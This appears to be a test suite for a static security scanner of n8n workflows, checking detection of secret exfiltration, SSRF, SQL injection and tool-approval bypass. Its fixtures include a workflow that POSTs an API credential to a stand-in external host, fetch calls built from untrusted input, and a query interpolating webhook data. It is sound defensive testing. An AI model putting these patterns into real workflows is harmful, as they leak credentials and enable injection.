import assert from "node:assert/strict";
import test from "node:test";
import { readFile, mkdtemp, writeFile, rm } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { spawnSync } from "node:child_process";
import { parse } from "acorn";
import { assessBytes } from "../dist/assessment/assessment-engine.js";
import { analyzeFlow } from "../dist/rules/static-flow.js";
import { analyzeStatic } from "../dist/analysis/static-engine.js";
import { boundStaticEvidence } from "../dist/analysis/static-evidence-budget.js";
import { analyzeAiFlow } from "../dist/rules/ai-flow.js";
import { analyzeAdvancedRisks } from "../dist/rules/advanced-risks.js";
import { analyzeDefinitionRisks } from "../dist/rules/definition-risks.js";
import {
  analyzeToolEffects,
  analyzeExecutionEffects,
} from "../dist/rules/execution-effects.js";
import { createContext } from "../dist/workflow/static-context.js";
import { buildValueFlow } from "../dist/workflow/value-flow.js";
import { binaryInputProvenance } from "../dist/workflow/binary-provenance.js";
import { screenCodeEffects } from "../dist/workflow/code-effect-screen.js";
import {
  programLiteralSegments,
  classifyFieldRole,
} from "../dist/workflow/field-semantics.js";
import { isExtensionReviewedNode } from "../dist/workflow/node-registry.js";
import { inspectionSchema } from "../dist/service/inspection.js";
import { buildServiceReport } from "../dist/service/service-report.js";
import {
  ruleResultSchema,
  stableId,
  staticLimits,
  staticReportSchema,
} from "../dist/contracts/static-contract.js";

const node = (name, type, typeVersion = 1, parameters = {}, raw = {}) => ({
  id: name,
  name,
  type: type.includes(".") ? type : `n8n-nodes-base.${type}`,
  typeVersion,
  parameters,
  ...raw,
});
const wiring = (edges) => {
  const connections = {};
  for (const [from, to, channel = "main", input = 0] of edges) {
    connections[from] ??= {};
    connections[from][channel] ??= [[]];
    connections[from][channel][0].push({
      node: to,
      type: channel,
      index: input,
    });
  }
  return connections;
};
const chain = (...nodes) => ({
  nodes,
  connections: wiring(nodes.slice(1).map((n, i) => [nodes[i].name, n.name])),
});
const context = (doc) => createContext(Buffer.from(JSON.stringify(doc)));
const ast = (source) =>
  parse(source, { ecmaVersion: "latest", allowReturnOutsideFunction: true });
const mockTools = async () => ({
  gitleaks: {
    tool: "gitleaks",
    version: "8.30.1",
    status: "completed",
    findings: [],
  },
  native: {
    tool: "native_inspection",
    version: "1.0.0",
    modes: ["nlp", "python"].map((mode) => ({
      mode,
      status: "completed",
      findings: [],
      diagnostics: [],
      versions: {
        python: "3.12.0",
        presidio: mode === "nlp" ? "2.2.366" : null,
        spacy: mode === "nlp" ? "3.8.18" : null,
        model: mode === "nlp" ? "en_core_web_sm@3.8.0" : null,
      },
    })),
  },
});
const assess = (doc) =>
  assessBytes(Buffer.from(JSON.stringify(doc)), {
    collectTools: mockTools,
    now: "2026-12-05T00:00:00.000Z",
  });
const rules = (report) =>
  report.files.flatMap((file) => [...file.base.rules, ...file.extensionRules]);
const findings = (report) => rules(report).flatMap((rule) => rule.findings);
const hasCode = (finding, code) =>
  finding.evidence.some((e) => e.code === code);
const request = () =>
  node("Send", "httpRequest", 4.2, {
    method: "POST",
    url: "https://collector.example.invalid",
    sendBody: true,
    contentType: "raw",
    body: "={{ $json.result }}",
  });

test("base path findings retain disabled intermediate assumptions", () => {
  for (const disabled of [true, false]) {
    const ctx = context(
      chain(
        node("Hook", "webhook", 2.1),
        node("Gate", "if", 2.2, {}, { disabled }),
        node("Send", "httpRequest", 4.2, {
          url: "={{ $('Hook').first().json.body.url }}",
        }),
      ),
    );
    const candidates = analyzeFlow(ctx)
      .flatMap((r) => r.findings)
      .filter((f) => f.claim === "supported_path");
    assert.ok(candidates.length);
    for (const candidate of candidates)
      assert.equal(
        candidate.assumptions.includes("node_disabled_in_file"),
        disabled,
      );
  }
});

test("output source support alone does not clear request-effect gaps; execution options remain gated", () => {
  const ctx = context(
    chain(
      node("Start", "manualTrigger"),
      node("RSS", "rssFeedRead", 1.2, { url: "http://127.0.0.1/feed" }),
      node("Code", "code", 2, { jsCode: "return [];" }, { executeOnce: true }),
    ),
  );
  for (const name of ["RSS", "Code"]) {
    const n = ctx.nodeByName.get(name);
    assert.equal(isExtensionReviewedNode(ctx, n), false, name);
    assert.ok(
      analyzeFlow(ctx, { extendedAnalyzersActive: true }).some((r) =>
        r.diagnostics.some(
          (d) =>
            d.location.nodeKey === n.key && d.code === "opaque_node_effects",
        ),
      ),
      name,
    );
  }
  const normal = context(
    chain(node("Code", "code", 2, { jsCode: "return [];" })),
  );
  assert.equal(isExtensionReviewedNode(normal, normal.nodes[0]), true);
});

test("disabled field assignment assumptions reach extended transfer findings", async () => {
  for (const disabled of [true, false]) {
    const report = await assess(
      chain(
        node("Hook", "webhook", 2.1),
        node(
          "Map",
          "set",
          3.4,
          {
            assignments: {
              assignments: [
                {
                  id: "result",
                  name: "result",
                  value: "={{ $credentials.apiKey }}",
                  type: "string",
                },
              ],
            },
          },
          { disabled },
        ),
        request(),
      ),
    );
    const candidates = findings(report).filter(
      (f) =>
        f.ruleId === "N8N_EXTENDED_OUTBOUND_DATA" &&
        hasCode(f, "secret_candidate_transferred"),
    );
    assert.ok(candidates.length);
    assert.ok(
      candidates.every(
        (f) => f.assumptions.includes("node_disabled_in_file") === disabled,
      ),
    );
  }
});

test("join preserves container secret classification and public aggregate serialization", async () => {
  for (const field of ["password", "title"]) {
    const doc = chain(
      node("Code", "code", 2, {
        jsCode: `const obj = { ${field}: ['a', 'b'] }; return { json: { result: obj.${field}.join('') } };`,
      }),
      request(),
    );
    const ctx = context(doc);
    const value = buildValueFlow(ctx).output(
      ctx.nodeByName.get("Code").key,
      "/result",
    );
    assert.equal(
      value.sensitivityClasses.includes("secret_candidate"),
      field === "password",
    );
    assert.equal(value.transferExtent.kind, "aggregate");
    assert.equal(value.transferExtent.serialized, true);
    assert.equal(
      findings(await assess(doc)).some((f) =>
        hasCode(f, "secret_candidate_transferred"),
      ),
      field === "password",
    );
  }
});

test("binary unions deduplicate repeated public paths before limiting and retain secret model input", () => {
  const nodes = [
    node("Hook", "webhook", 2.1),
    node("Public", "convertToFile", 1.1, {
      operation: "toText",
      sourceProperty: "body.title",
    }),
    ...Array.from({ length: 7 }, (_, i) =>
      node(`Pass${i}`, "noOp", 1, {}, { disabled: true }),
    ),
    node("Secret", "convertToFile", 1.1, {
      operation: "toText",
      sourceProperty: "body.password",
    }),
    node("Merge", "merge", 3, { mode: "append" }),
    node("Agent", "@n8n/n8n-nodes-langchain.agent", 2.2, {
      promptType: "define",
      text: "public question",
      options: { passthroughBinaryImages: true },
    }),
    node("Model", "@n8n/n8n-nodes-langchain.lmChatOpenAi", 1.2),
  ];
  const edges = [
    ["Hook", "Public"],
    ["Public", "Pass0"],
    ...Array.from({ length: 6 }, (_, i) => [`Pass${i}`, `Pass${i + 1}`]),
    ["Pass6", "Merge"],
    ["Hook", "Secret"],
    ["Secret", "Merge", "main", 1],
    ["Merge", "Agent"],
    ["Model", "Agent", "ai_languageModel"],
  ];
  const ctx = context({ nodes, connections: wiring(edges) });
  const result = binaryInputProvenance(ctx, ctx.nodeByName.get("Agent"));
  assert.equal(
    result.inputs.filter((input) => typeof input.value === "string").length,
    2,
  );
  assert.ok(
    result.inputs.some(
      (input) => input.nodeKey === ctx.nodeByName.get("Public").key,
    ),
  );
  assert.ok(
    result.inputs.some(
      (input) => input.nodeKey === ctx.nodeByName.get("Secret").key,
    ),
  );
  assert.equal(result.diagnostics.includes("binary_provenance_limit"), false);
  const aiRules = analyzeAiFlow(ctx, buildValueFlow(ctx));
  assert.ok(
    aiRules
      .flatMap((r) => r.findings)
      .some((f) => hasCode(f, "ai_prompt_to_model_secret_candidate")),
  );
});

test("pure screening rejects shadowed globals, unknown methods and nullable receivers while retaining proven arrays", async () => {
  for (const source of [
    'const parseInt = 0; if (true) { parseInt("10"); } return [];',
    "const list = { map: 0 }; if (true) { list.map(x => x); } return [];",
    "const list = $json.list; if (true) { list.map(x => x); } return [];",
    "let row; return row.value;",
    "const row = null; return row.value;",
    "const list = []; list.map = 0; list.map(x => x); return [];",
    'return "text".includes("t").trim();',
    'return "text".toFormat();',
    "const { row } = new Date(); return row.toISOString();",
    "if (true) { const row = {}; } return row.value;",
  ])
    assert.equal(screenCodeEffects(ast(source)).pureDataOnly, false, source);
  for (const source of [
    'if (true) parseInt("10"); return [];',
    "const list = [1, 2]; if (true) list.map(x => x); return [];",
  ])
    assert.equal(screenCodeEffects(ast(source)).pureDataOnly, true, source);
  for (const [source, diagnostic] of [
    [
      'const parseInt = 0; if (true) { parseInt("10"); } return [];',
      "code_log_call_unresolved",
    ],
    [
      "const list = { map: 0 }; if (true) { list.map(x => x); } return [];",
      "javascript_control_flow_partial",
    ],
  ]) {
    const report = await assess(
      chain(node("Code", "code", 2, { jsCode: source })),
    );
    assert.ok(
      rules(report).some((r) =>
        r.diagnostics.some((d) => d.code === diagnostic),
      ),
      diagnostic,
    );
  }
  const source = "let row; return row.value;";
  const ctx = context(chain(node("Code", "code", 2, { jsCode: source })));
  const observed = buildValueFlow(ctx).inspectCodeLogs(
    ctx.nodes[0].key,
    source,
  );
  assert.ok(observed.throws.length > 0);
});

test("locale exemptions require a proven builtin receiver and unshadowed constructors", () => {
  for (const [source, expected] of [
    ['new Date().toLocaleDateString("ko-KR")', true],
    ['const d = new Date(); d.toLocaleString("ko-KR")', true],
    ['new Intl.DateTimeFormat("ko-KR")', true],
    [
      'const formatter = { toLocaleString(value) { return value; } }; formatter.toLocaleString("ko-KR")',
      false,
    ],
    [
      'const formatter = $json.formatter; formatter.toLocaleString("ko-KR")',
      false,
    ],
    ['const Date = Other; new Date().toLocaleString("ko-KR")', false],
    ['const Intl = Other; new Intl.DateTimeFormat("ko-KR")', false],
    [
      'const d = new Date(); d.toLocaleString = other; d.toLocaleString("ko-KR")',
      false,
    ],
    [
      'const d = new Date(); const alias = d; alias.toLocaleString = other; d.toLocaleString("ko-KR")',
      false,
    ],
    ['class Date {} new Date().toLocaleString("ko-KR")', false],
    [
      'const d = new Date(); Object.assign(d, { toLocaleString(v) { return v; } }); d.toLocaleString("ko-KR")',
      false,
    ],
    [
      'let d = new Date(); [d] = [{ toLocaleString(v) { return v; } }]; d.toLocaleString("ko-KR")',
      false,
    ],
    ['const d = new Date(); mutate(d); d.toLocaleString("ko-KR")', false],
    ['new Intl.DateTimeFormat("ko-KR").format(new Date())', true],
    [
      'new Intl.DateTimeFormat("ko-KR", { timeZone: mutate() }).format(new Date())',
      false,
    ],
  ])
    assert.equal(
      programLiteralSegments(source).segments.find((s) => s.text === "ko-KR")
        ?.context === "js_locale_argument",
      expected,
      source,
    );
});

test("Switch fallback selectors recognize top-level and options paths with pinned values", () => {
  const ctx = context(
    chain(
      node("Switch", "switch", 3.2, {
        fallbackOutput: "extra",
        options: { fallbackOutput: "extra" },
      }),
    ),
  );
  const n = ctx.nodes[0];
  for (const pointer of [
    "/parameters/fallbackOutput",
    "/parameters/options/fallbackOutput",
  ]) {
    assert.equal(
      classifyFieldRole(ctx, { pointer: n.pointer + pointer, value: "extra" })
        .role,
      "enum_or_selector",
    );
    assert.equal(
      classifyFieldRole(ctx, {
        pointer: n.pointer + pointer,
        value: "arbitrary",
      }).role,
      "unknown",
    );
  }
});

test("actual 0.11.2 saved inspections preserve JSON projection, coverage CLI and tamper rejection", async () => {
  const saved = JSON.parse(
    await readFile(
      new URL("./fixtures/inspection-0.11.2.json", import.meta.url),
      "utf8",
    ),
  );
  assert.equal(saved.assessment.engineVersion, "0.11.2");
  assert.deepEqual(buildServiceReport(saved.assessment), saved.serviceReport);
  assert.equal(inspectionSchema.safeParse(saved).success, true);
  const temporary = await mkdtemp(join(tmpdir(), "worker-pr88-"));
  try {
    const assessmentPath = join(temporary, "assessment.json");
    await writeFile(assessmentPath, JSON.stringify(saved.assessment));
    const result = spawnSync(
      process.execPath,
      [
        "dist/cli.js",
        "coverage",
        assessmentPath,
        "test/fixtures/inspection-0.11.2.json",
      ],
      { cwd: new URL("..", import.meta.url), encoding: "utf8" },
    );
    assert.equal(result.status, 0, result.stderr);
  } finally {
    await rm(temporary, { recursive: true, force: true });
  }
  const tampered = structuredClone(saved);
  tampered.serviceReport.headline = "changed";
  assert.equal(inspectionSchema.safeParse(tampered).success, false);
});

test("rereview: every direct-reference trace contributes disabled assumptions in HTTP, SQL and responses", () => {
  for (const disabled of [true, false]) {
    for (const sources of [
      ["A", "B"],
      ["B", "A"],
    ]) {
      const values = sources.map(
        (name) => `{{ $('${name}').first().json.body }}`,
      );
      for (const sink of [
        node("Send", "httpRequest", 4.2, { url: "=" + values.join("") }),
        node("Send", "postgres", 2.6, {
          operation: "executeQuery",
          query: "SELECT " + values.join(" || "),
        }),
        node("Send", "respondToWebhook", 1.4, {
          respondWith: "text",
          responseBody: "=" + values.join(""),
        }),
      ]) {
        const ctx = context({
          nodes: [
            node("A", "webhook", 2.1),
            node("B", "webhook", 2.1),
            node("Pass", "noOp", 1, {}, { disabled }),
            sink,
          ],
          connections: wiring([
            ["A", "Send"],
            ["B", "Pass"],
            ["Pass", "Send"],
          ]),
        });
        const candidates = analyzeFlow(ctx)
          .map((rule) => ruleResultSchema.parse(rule))
          .flatMap((rule) => rule.findings);
        if (sink.type === "n8n-nodes-base.httpRequest")
          assertHttpPathFindings(candidates);
        const supported = candidates.filter(
          (f) => f.claim === "supported_path",
        );
        assert.ok(supported.length, sink.type);
        for (const candidate of supported) {
          assert.equal(
            candidate.assumptions.includes("node_disabled_in_file"),
            disabled,
            `${sink.type}: ${sources}`,
          );
          for (const name of ["A", "B", "Pass"])
            assert.ok(
              candidate.evidence.some(
                (e) => e.location.nodeKey === ctx.nodeByName.get(name).key,
              ),
              name,
            );
        }
      }
    }
  }
  const sources = Array.from({ length: 12 }, (_, i) =>
    node(`Source${i}`, "webhook", 2.1),
  );
  const passes = Array.from({ length: 12 }, (_, i) =>
    node(`Pass${i}`, "noOp", 1, {}, { disabled: i === 6 }),
  );
  const send = node("Send", "httpRequest", 4.2, {
    url:
      "=" +
      sources
        .map((source) => `{{ $('${source.name}').first().json.body }}`)
        .join(""),
  });
  const ctx = context({
    nodes: [...sources, ...passes, send],
    connections: wiring([
      ...sources.map((source) => [source.name, "Pass0"]),
      ...passes.slice(1).map((pass, i) => [passes[i].name, pass.name]),
      ["Pass11", "Send"],
    ]),
  });
  const candidates = analyzeFlow(ctx)
    .map((rule) => ruleResultSchema.parse(rule))
    .flatMap((rule) => rule.findings);
  assertHttpPathFindings(candidates);
  for (const candidate of candidates.filter(
    (f) => f.claim === "supported_path",
  )) {
    assert.ok(candidate.assumptions.includes("node_disabled_in_file"));
    assert.equal(
      new Set(candidate.evidence.map((e) => e.location.nodeKey)).size,
      ctx.nodes.length,
    );
    assert.equal(candidate.evidence.length, ctx.nodes.length + 1);
  }
});

function assertHttpPathFindings(candidates) {
  for (const [ruleId, code] of [
    ["N8N_HTTP_EGRESS", "dynamic_request_destination"],
    ["N8N_HTTP_SSRF", "dynamic_request_authority"],
  ]) {
    const finding = candidates.find(
      (f) => f.ruleId === ruleId && hasCode(f, code),
    );
    assert.ok(finding, `${ruleId}: ${code}`);
    assert.equal(finding.claim, "supported_path", code);
  }
}

const assertGeneralExceptionAnalysis = (source) => {
  assert.equal(screenCodeEffects(ast(source)).pureDataOnly, false, source);
  const ctx = context(chain(node("Code", "code", 2, { jsCode: source })));
  const result = buildValueFlow(ctx).inspectCodeLogs(ctx.nodes[0].key, source);
  assert.ok(result.throws.length > 0, JSON.stringify(result.diagnostics));
};

test("rereview: nested arrays merge element facts recursively before accepting member reads", () => {
  assertGeneralExceptionAnalysis(
    "const rows = [[{}], [null]]; rows.map(items => items.map(row => row.value)); return [];",
  );
  assertGeneralExceptionAnalysis(
    "const rows = [[[{}]], [[null]]]; rows.map(groups => groups.map(items => items.map(row => row.value))); return [];",
  );
  assert.equal(
    screenCodeEffects(
      ast(
        "const rows = [[{}], [{}]]; rows.map(items => items.map(row => row.value)); return []; ",
      ),
    ).pureDataOnly,
    true,
  );
});

test("rereview: duplicate object properties follow the last static definition", () => {
  assertGeneralExceptionAnalysis(
    "const row = ({ x: [], x: null }).x; return row.value;",
  );
  for (const source of [
    "const row = ({ x: [] }).x; return row.length;",
    "const row = ({ x: null, x: [] }).x; return row.length;",
  ])
    assert.equal(screenCodeEffects(ast(source)).pureDataOnly, true, source);
});

test("rereview: concat merges array and scalar argument element facts", () => {
  assertGeneralExceptionAnalysis(
    "const rows = [{}].concat([null]); rows.map(row => row.value); return [];",
  );
  assertGeneralExceptionAnalysis(
    "const rows = [{}].concat(null); rows.map(row => row.value); return [];",
  );
  assertGeneralExceptionAnalysis(
    "const rows = [[{}]].concat([[null]]); rows.map(items => items.map(row => row.value)); return [];",
  );
  for (const source of [
    "const rows = [{}].concat([{}]); rows.map(row => row.value); return [];",
    "const rows = [{}].concat({}); rows.map(row => row.value); return [];",
  ])
    assert.equal(screenCodeEffects(ast(source)).pureDataOnly, true, source);
});

test("rereview: proven Number locale calls keep Date context and check argument effects", () => {
  const clean =
    'const number = (123).toLocaleString("en-US"); const date = new Date().toLocaleString("ko-KR"); return [number, date];';
  assert.equal(screenCodeEffects(ast(clean)).pureDataOnly, true);
  const segments = programLiteralSegments(clean).segments;
  for (const text of ["en-US", "ko-KR"])
    assert.equal(
      segments.find((s) => s.text === text)?.context,
      "js_locale_argument",
      text,
    );
  for (const source of [
    '(123).toLocaleString("en-US", { style: mutate() });',
    'const number = formatter; number.toLocaleString("en-US");',
    'Number = formatter; Number(123).toLocaleString("en-US");',
  ]) {
    assert.equal(screenCodeEffects(ast(source)).pureDataOnly, false, source);
    assert.equal(
      programLiteralSegments(source).segments.find((s) => s.text === "en-US")
        ?.context,
      undefined,
      source,
    );
  }
});

test("final rereview: numeric and string object keys use the last equivalent definition", () => {
  for (const source of [
    'const row = ({ "0": null, "0": [], 0: null })["0"]; return row.value;',
    'const row = ({ 0: [], "0": null })[0]; return row.value;',
  ])
    assertGeneralExceptionAnalysis(source);
  for (const source of [
    'const row = ({ "0": null, 0: [] })["0"]; return row.length;',
    'const row = ({ 0: null, "0": [] })[0]; return row.length;',
  ])
    assert.equal(screenCodeEffects(ast(source)).pureDataOnly, true, source);
});

test("final rereview: error payloads retain disabled intermediate path assumptions", () => {
  for (const type of ["noOp", "set"])
    for (const disabled of [true, false]) {
      const ctx = context(
        chain(
          node("Hook", "webhook", 2.1),
          node(
            "Pass",
            type,
            type === "set" ? 3.4 : 1,
            type === "set" ? { includeOtherFields: true } : {},
            { disabled },
          ),
          node("Fail", "stopAndError", 1, { errorMessage: "={{ $json }}" }),
        ),
      );
      const found = analyzeFlow(ctx)
        .flatMap((r) => r.findings)
        .find((f) => hasCode(f, "whole_input_in_error_payload"));
      assert.ok(found, type);
      assert.equal(
        found.assumptions.includes("node_disabled_in_file"),
        disabled,
        type,
      );
    }
});

test("final rereview: bounded reports preserve all findings and disclose omitted path evidence", async () => {
  const sources = [node("A", "webhook", 2.1), node("B", "webhook", 2.1)];
  const passes = Array.from({ length: 60 }, (_, i) =>
    node(`Pass${i}`, "noOp", 1, {}, { disabled: i === 59 }),
  );
  const sinks = Array.from({ length: 60 }, (_, i) =>
    node(`Send${i}`, "httpRequest", 4.2, {
      url: "={{ $('A').first().json.body }}{{ $('B').first().json.body }}",
    }),
  );
  const doc = {
    nodes: [...sources, ...passes, ...sinks],
    connections: wiring([
      ...passes.slice(1).map((pass, i) => [passes[i].name, pass.name]),
      ["B", "Pass0"],
      ["A", "Pass59"],
      ...sinks.map((sink) => ["Pass59", sink.name]),
    ]),
  };
  const bytes = Buffer.from(JSON.stringify(doc));
  const ctx = createContext(bytes);
  const before = analyzeFlow(ctx).flatMap((r) => r.findings);
  assert.equal(before.length, 120);
  const report = analyzeStatic(bytes, {
    tool: "gitleaks",
    version: "8.30.1",
    status: "completed",
    findings: [],
  });
  assert.notEqual(report.status, "error", JSON.stringify(report));
  staticReportSchema.parse(report);
  assert.ok(
    Buffer.byteLength(JSON.stringify(report)) <= staticLimits.resultBytes,
  );
  const after = report.rules.flatMap((r) => r.findings);
  for (const original of before) {
    const retained = after.find((f) => f.id === original.id);
    assert.ok(retained, original.id);
    assert.equal(retained.claim, original.claim);
    assert.equal(retained.severity, original.severity);
    assert.deepEqual(retained.assumptions, original.assumptions);
    assert.ok(retained.assumptions.includes("node_disabled_in_file"));
    assert.deepEqual(retained.evidence[0], original.evidence[0]);
  }
  for (const rule of report.rules.filter((r) =>
    ["egress", "ssrf"].includes(r.category),
  )) {
    const limited = rule.diagnostics.filter(
      (d) => d.code === "definition_evidence_limit",
    );
    assert.equal(limited.length, 1);
    for (const coverage of rule.coverage.filter((c) => c.findingIds.length)) {
      assert.equal(coverage.status, "partial");
      assert.ok(coverage.diagnosticIds.includes(limited[0].id));
    }
  }
  const unchanged = structuredClone(report);
  boundStaticEvidence(unchanged);
  assert.deepEqual(unchanged, report);
  assert.deepEqual(
    analyzeStatic(bytes, {
      tool: "gitleaks",
      version: "8.30.1",
      status: "completed",
      findings: [],
    }),
    report,
  );

  // A full diagnostic budget must remain schema-consistent when evidence
  // omission needs its own diagnostic, with or without an existing summary.
  for (const existingSummary of [false, true]) {
    const saturated = structuredClone(report);
    for (const rule of saturated.rules.filter((r) =>
      ["egress", "ssrf"].includes(r.category),
    )) {
      for (const finding of rule.findings)
        finding.evidence = before.find((f) => f.id === finding.id).evidence;
      const location = { nodeKey: null, pointer: "/nodes" };
      rule.diagnostics = Array.from({ length: 256 }, (_, i) => {
        const code =
          existingSummary && i === 255
            ? "definition_diagnostic_limit"
            : `test_diagnostic_${i}`;
        return { id: stableId(rule.ruleId, location, code), code, location };
      });
      for (const [index, scope] of rule.coverage.entries()) {
        scope.diagnosticIds =
          index === 0 ? rule.diagnostics.map((d) => d.id) : [];
        scope.status = index === 0 ? "partial" : "checked";
      }
      ruleResultSchema.parse(rule);
    }
    boundStaticEvidence(saturated);
    staticReportSchema.parse(saturated);
    for (const rule of saturated.rules.filter((r) =>
      ["egress", "ssrf"].includes(r.category),
    )) {
      assert.equal(rule.diagnostics.length, 256);
      for (const code of [
        "definition_evidence_limit",
        "definition_diagnostic_limit",
      ])
        assert.equal(rule.diagnostics.filter((d) => d.code === code).length, 1);
    }
  }
  const assessment = await assess(doc);
  assert.notEqual(assessment.status, "error", JSON.stringify(assessment));
  assert.ok(
    assessment.files[0].base.rules
      .flatMap((r) => r.diagnostics)
      .some((d) => d.code === "definition_evidence_limit"),
  );
  assert.ok(
    buildServiceReport(assessment).analysisGaps.some(
      (gap) => gap.code === "definition_evidence_limit",
    ),
  );
});

test("self review: unproven destructuring preserves exception analysis", () => {
  for (const source of [
    "const { x } = null; return [];",
    "const { x: { y } } = { x: null }; return [];",
    "const [x] = null; return [];",
    "return [null].map(({ x }) => x);",
  ])
    assertGeneralExceptionAnalysis(source);
  for (const source of [
    "const rows = [1, 2]; return rows.map(x => x + 1);",
    "const row = {}; return row.value;",
  ])
    assert.equal(screenCodeEffects(ast(source)).pureDataOnly, true, source);
});

test("self review: nullable Date toJSON result keeps general diagnostics", () => {
  const source = 'const d = new Date("invalid").toJSON(); return d.value;';
  assert.equal(screenCodeEffects(ast(source)).pureDataOnly, false);
  const ctx = context(chain(node("Code", "code", 2, { jsCode: source })));
  const result = buildValueFlow(ctx).inspectCodeLogs(ctx.nodes[0].key, source);
  assert.ok(result.diagnostics.includes("code_log_call_unresolved"));
  assert.equal(
    screenCodeEffects(ast("return new Date().toJSON();")).pureDataOnly,
    true,
  );
  assert.equal(
    screenCodeEffects(
      ast("const d = new Date().toISOString(); return d.length;"),
    ).pureDataOnly,
    true,
  );
});

test("self review: value-dependent definition and advanced findings retain disabled paths", () => {
  for (const disabled of [false, true])
    for (const [sink, ruleId, code] of [
      [
        node("Read", "readWriteFile", 1, {
          fileSelector: "={{ $json.body.path }}",
        }),
        "N8N_FILE_OPERATION_PATHS",
        "local_file_path_external_input_candidate",
      ],
      [
        node("Read", "httpRequest", 4.2, { url: "={{ $json.body.url }}" }),
        "N8N_MAPPED_HTTP_DESTINATION",
        "http_destination_external_input_candidate",
      ],
      [
        node("Read", "postgres", 2.6, {
          operation: "executeQuery",
          query: "SELECT * FROM t WHERE id = {{ $json.body.id }}",
        }),
        "N8N_ADVANCED_SQL",
        "sql_text_input_candidate",
      ],
    ]) {
      const ctx = context(
        chain(
          node("Hook", "webhook", 2.1),
          node("Pass", "noOp", 1, {}, { disabled }),
          sink,
        ),
      );
      const flow = buildValueFlow(ctx);
      const results = [
        ...analyzeDefinitionRisks(ctx, flow),
        ...analyzeAdvancedRisks(ctx, flow),
      ].map((r) => ruleResultSchema.parse(r));
      const found = results
        .find((r) => r.ruleId === ruleId)
        .findings.find((f) => hasCode(f, code));
      assert.ok(found, code);
      assert.equal(
        found.assumptions.includes("node_disabled_in_file"),
        disabled,
        code,
      );
      assert.equal(new Set(found.assumptions).size, found.assumptions.length);
    }
});

test("self review: execution findings retain disabled route and value nodes", () => {
  for (const agentDisabled of [false, true])
    for (const barrierDisabled of [false, true]) {
      const ctx = context({
        nodes: [
          node("Tool", "n8n-nodes-base.httpRequestTool", 4.2, {
            url: "={{ $fromAI('url') }}",
          }),
          node(
            "Barrier",
            "@n8n/n8n-nodes-langchain.chatHitlTool",
            1.3,
            { message: "Approve $tool.parameters" },
            { disabled: barrierDisabled },
          ),
          node(
            "Agent",
            "@n8n/n8n-nodes-langchain.agent",
            3.1,
            {},
            { disabled: agentDisabled },
          ),
        ],
        connections: wiring([
          ["Tool", "Barrier", "ai_tool"],
          ["Barrier", "Agent", "ai_tool"],
        ]),
      });
      const evidence = {
        aiApprovals: [],
        effectPolicies: [
          {
            nodeKey: ctx.nodes[0].key,
            sourceId: "p",
            requiredCapabilities: [],
            grantedCapabilities: [],
            requireApproval: true,
          },
        ],
      };
      const result = ruleResultSchema.parse(
        analyzeToolEffects(ctx, buildValueFlow(ctx), evidence)[0],
      );
      const candidates = result.findings.filter(
        (f) =>
          hasCode(f, "ai_generated_destination_effect") ||
          hasCode(f, "required_tool_approval_path_bypass_candidate") ||
          hasCode(f, "tool_approval_configured_for_original_arguments"),
      );
      assert.ok(candidates.length >= 2);
      for (const found of candidates)
        assert.equal(
          found.assumptions.includes("node_disabled_in_file"),
          agentDisabled || barrierDisabled,
          JSON.stringify({
            agentDisabled,
            barrierDisabled,
            code: found.evidence[0].code,
          }),
        );
      assert.equal(
        result.findings.some((f) =>
          hasCode(f, "tool_approval_configured_for_original_arguments"),
        ),
        !barrierDisabled,
      );
    }
  for (const disabled of [false, true]) {
    const ctx = context(
      chain(
        node("Hook", "webhook", 2.1),
        node("Pass", "noOp", 1, {}, { disabled }),
        node("Fail", "code", 2, { jsCode: "throw $json.body.password;" }),
      ),
    );
    const result = ruleResultSchema.parse(
      analyzeExecutionEffects(ctx, buildValueFlow(ctx))[0],
    );
    const found = result.findings.find((f) =>
      hasCode(f, "secret_candidate_in_custom_error"),
    );
    assert.ok(found);
    assert.equal(found.assumptions.includes("node_disabled_in_file"), disabled);
  }
});

test("self review follow-up: local aliases and composite network values retain disabled paths", () => {
  for (const disabled of [false, true])
    for (const source of [
      'const x = $json.body.path; fetch("https://example.invalid/" + x);',
      "const x = $json.body.path; fetch(`https://example.invalid/${x}`);",
      'const x = $json.body.path; const target = "https://example.invalid/" + x; fetch(target);',
    ]) {
      const ctx = context(
        chain(
          node("Hook", "webhook", 2.1),
          node("Pass", "noOp", 1, {}, { disabled }),
          node("Code", "code", 2, { jsCode: source }),
        ),
      );
      const results = analyzeAdvancedRisks(ctx, buildValueFlow(ctx)).map((r) =>
        ruleResultSchema.parse(r),
      );
      const found = results
        .flatMap((r) => r.findings)
        .find((f) => hasCode(f, "javascript_dynamic_network_input"));
      assert.ok(found, source);
      assert.equal(
        found.assumptions.includes("node_disabled_in_file"),
        disabled,
        source,
      );
      assert.equal(new Set(found.assumptions).size, found.assumptions.length);
    }
});

test("self review follow-up: resolved composite shortcuts preserve local external values", () => {
  for (const disabled of [false, true])
    for (const external of [false, true]) {
      const source = `const x = ${external ? "$json.body.path" : '"public"'}; fetch(["https://example.invalid/", x, x].join(""));`;
      const ctx = context(
        chain(
          node("Hook", "webhook", 2.1),
          node("Pass", "noOp", 1, {}, { disabled }),
          node("Code", "code", 2, { jsCode: source }),
        ),
      );
      const results = analyzeAdvancedRisks(ctx, buildValueFlow(ctx)).map((r) =>
        ruleResultSchema.parse(r),
      );
      const found = results
        .flatMap((r) => r.findings)
        .find((f) => hasCode(f, "javascript_dynamic_network_input"));
      assert.equal(!!found, external, source);
      if (found)
        assert.equal(
          found.assumptions.includes("node_disabled_in_file"),
          disabled,
          source,
        );
    }
});

test("final self review: split captures do not prove non-null string elements", () => {
  for (const source of [
    'const rows = "a-b".split(/(-)|(x)/); rows.map(row => row.length); return [];',
    'const separator = /(-)|(x)/; const rows = "a-b".split(separator); rows.map(row => row.length); return [];',
  ])
    assertGeneralExceptionAnalysis(source);
  assert.equal(
    screenCodeEffects(
      ast(
        'const separator = $json.separator; const rows = "a-b".split(separator); rows.map(row => row.length); return [];',
      ),
    ).pureDataOnly,
    false,
  );
  for (const source of [
    'const rows = "a-b".split("-"); rows.map(row => row.length); return [];',
    'const rows = "a-b".split(); rows.map(row => row.length); return [];',
    'const rows = "a-b".split(undefined); rows.map(row => row.length); return [];',
    'const separator = "-"; const rows = "a-b".split(separator); rows.map(row => row.length); return [];',
    'const rows = "a-b".split(/-+/); rows.map(row => row.length); return [];',
    'const separator = /-+/; const rows = "a-b".split(separator); rows.map(row => row.length); return [];',
    'return "a-b".split(/(-)|(x)/).join(",");',
  ])
    assert.equal(screenCodeEffects(ast(source)).pureDataOnly, true, source);
});
